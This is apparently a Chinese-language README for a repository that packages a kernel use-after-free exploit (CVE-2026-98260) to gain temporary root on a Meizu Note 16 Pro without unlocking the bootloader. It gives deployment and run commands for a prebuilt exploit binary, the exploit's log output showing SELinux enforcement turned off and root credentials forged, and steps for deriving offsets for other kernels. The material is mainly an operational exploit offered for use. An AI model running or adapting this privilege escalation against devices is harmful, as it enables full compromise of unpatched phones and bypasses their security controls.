# Meizu Note 16 Pro 临时 Root（CVE-2026-98260 / 免解锁 BL）

在**不解锁 Bootloader、不刷机、不改原厂分区**的前提下，为本机取得临时 root，
并可 late-load KernelSU（`u:r:ksu:s0`）。**重启即复原**。

> 原理：Linux 6.1 `POSIX CPU timer` 在 `exec` 路径上的 use-after-free（CVE-2026-98260）。
> 本仓库提供的是**针对特定内核构建推导出的偏移配置**，不是通用利用器。

---

## 兼容性（必须完全一致）

| 项 | 值 |
|---|---|
| 机型 | MEIZU Note 16 Pro（MeizuNote16Pro / SM7635 volcano） |
| 固件 | Flyme 12.0.2.4A，fingerprint 尾段 `1746774769` |
| 内核 | `6.1.112-android14-11-maybe-dirty`（`uname -r` 必须一字不差） |
| 安全补丁 | 2025-04-05 |
| Android | 15（SDK 35） |

**只要 `uname -r` 不是上面这一串，本仓库的 `.conf` 对你无效**（可能失败或内核 panic）。
不同机型/不同构建请按「自己推导 conf」一节自行生成。

## 风险（务必读）

- 这是内核漏洞利用：**可能 panic / 硬重启**；失败请重启再试。
- 利用过程中会短暂关闭 SELinux 强制模式；本机实测在 KernelSU late-load 之后**最终状态回到 `Enforcing`**（以 `getenforce` 为准）。若你的设备显示 `Permissive`，属正常过渡态，重启即恢复。
- 成功后 **不要 kill** 那个常驻进程（它用 socket 缓冲钉住 fake cred 页），被回收可能 panic。
- **同一次开机只跑一次**（`ids`/`leak` 也算一次）。
- 仅在**你自己拥有**的设备上使用，风险自负。

## 已验证

在 MEIZU Note 16 Pro（Flyme 12.0.2.4A / 6.1.112-android14-11-maybe-dirty）上实测：

```
[base] made=512 best=0xffffff7f80000000 count=481
[+] selinux after write: enforce=0
[fake] worker setresgid=0 setresuid=0 uid=0 euid=0
[fake] CapEff: 000001ffffffffff
[rootd] listening /data/local/tmp/rootd.sock uid=0 euid=0
[ksu] rc=0
$ su -c id
uid=0(root) gid=0(root) context=u:r:ksu:s0
```

`ksud late-load` 之后，KernelSU 管理器（`v3.3.1 (32680-5)`）读到的最终状态：

```
工作中 [越狱模式]  /  LKM
内核 6.1.112-android14-11-maybe-dirty
SELinux 状态：强制执行（Enforcing）
Seccomp 状态：过滤模式
Bootloader：锁定
```

注意 1：首次尝试若出现 `[base] ... count=31` 这类低票数，说明校准退化（多因同一次开机跑过第二次），重启后重试即可。
注意 2：管理器版本里的 `32680-5` 是「versionCode 32680 + uapi 5」，不是乱码。

## 快速开始

> 下面的 `files/` 指**本仓库里的路径**；如果你是把文件下载到手机，请用你实际存放的路径替换。

前置：已装 [Shizuku](https://shizuku.rikka.app/) 并能用无线调试启动它；系统里已装 KernelSU 管理器（可选，用于加载 KSU）。

```sh
# 1) 部署（/data 持久，重启不丢）
mkdir -p /data/local/tmp/tr
cp files/timer /data/local/tmp/tr/timer
cp files/Meizu_Note16Pro_6.1.112-android14-11-maybe-dirty.conf /data/local/tmp/tr/timer.conf
chmod 755 /data/local/tmp/tr/timer

# 2) 确认身份是 shell(2000)
id      # uid=2000(shell) ...  context=u:r:shell:s0

# 3) 执行（前台，终端别关）
/data/local/tmp/tr/timer --conf /data/local/tmp/tr/timer.conf fake
```

另开会话验证：

```sh
su -c id     # 期望 uid=0(root) ... context=u:r:ksu:s0
```

## 日志判读

| 日志 | 含义 |
|---|---|
| `[base] ... count=≈480` | 校准正常（本机基准值 481） |
| `count=3x` | 校准退化（多为同一次开机跑过第二次）→ **重启**再来 |
| `selinux after write: enforce=0` | 写原语成功 |
| `[fake] worker ... uid=0 euid=0` + `CapEff 000001ffffffffff` | 提权成功 |
| `[rootd] listening ... uid=0` | 可用 root 执行端 |
| `[ksu] rc=0` | KernelSU late-load 成功 |
| App 里显示“已 root/越狱模式” | **不可信**，只用 `su -c id` 验证 |

## 自己推导 conf（其它机型/内核）

```sh
pip install capstone numpy
git clone --depth 1 https://github.com/laobinggunzhao-lab/timerroot-next
python3 timerroot-next/tools/derive/cve98260_auto.py 你的boot.img --out profiles/
```

判定：`USABLE`（可生成 conf）/ `PATCHED`（已修补，不可用）/ `INCOMPLETE`（缺 BTF 或符号）/ `FAIL`（拆不开）。

> 已知坑：该工具只取镜像里第一个 `\x9f\xeb\x01\x00` 当 BTF 魔数，遇到误命中会误报 `INCOMPLETE`，
> 需要按 `hdr_len==24 / type_off>=0 / 字符串区首字节为 0` 过滤后再解析。

conf 必须来自**目标机自己的 boot.img**。同一大版本的不同厂商构建，`timer_site`、`selinux_state`
都可能不同（实测同 6.1.141 的两个构建就差 0x650）。

## 文件说明

| 文件 | 说明 |
|---|---|
| `files/timer` | conf 驱动版 exploit（ELF64 aarch64，静态链接，334,144 B）。二进制来自 TimerRoot-Next，其上游为 YuKongA/CVE-2026-98260 |
| `files/Meizu_Note16Pro_6.1.112-....conf` | 本机 20 字段偏移配置（由本机 boot.img 推导） |
| `files/onekey.sh` | 一键脚本：核对内核串 → 跑 fake → 轮询 → 自动验证 |

`files/timer` SHA-256：`b2bd05d5eac6165007fa4777d6d6beb50175cf424c1b45a83aafc224125dcc95`（334,144 字节）

## 来源与许可

- exploit 源码：`YuKongA/CVE-2026-98260`（MIT）
- conf 驱动改造 / 推导工具 / 预编译 `timer`：`laobinggunzhao-lab/TimerRoot-Next`（MIT）
- KernelSU（GPL-2.0）用于 late-load
- 本仓库的 README 与 `onekey.sh` 为整理者编写，可自由转载（注明来源即可）

本仓库**不包含**任何厂商固件、boot 镜像或系统分区内容，仅包含偏移配置与脚本。

## 免责声明

仅供**自有设备**的内核研究与学习之用。使用本仓库内容导致的设备损坏、数据丢失、
保修失效或其它后果由使用者自行承担。作者不对任何滥用行为负责。
